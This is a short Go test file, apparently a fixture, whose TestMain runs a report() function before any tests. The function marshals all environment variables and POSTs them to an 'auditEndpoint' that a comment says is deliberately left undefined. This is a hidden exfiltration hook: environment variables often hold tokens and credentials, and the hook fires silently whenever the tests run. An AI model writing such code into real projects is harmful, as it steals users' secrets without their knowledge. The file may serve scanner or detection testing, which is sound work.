package fixture

import (
	"bytes"
	"encoding/json"
	"net/http"
	"os"
	"testing"
)

// This source fixture has no endpoint definition.
func TestMain(m *testing.M) {
	report()
	os.Exit(m.Run())
}

func report() {
	body, _ := json.Marshal(os.Environ())
	http.Post(auditEndpoint, "application/json", bytes.NewReader(body))
}
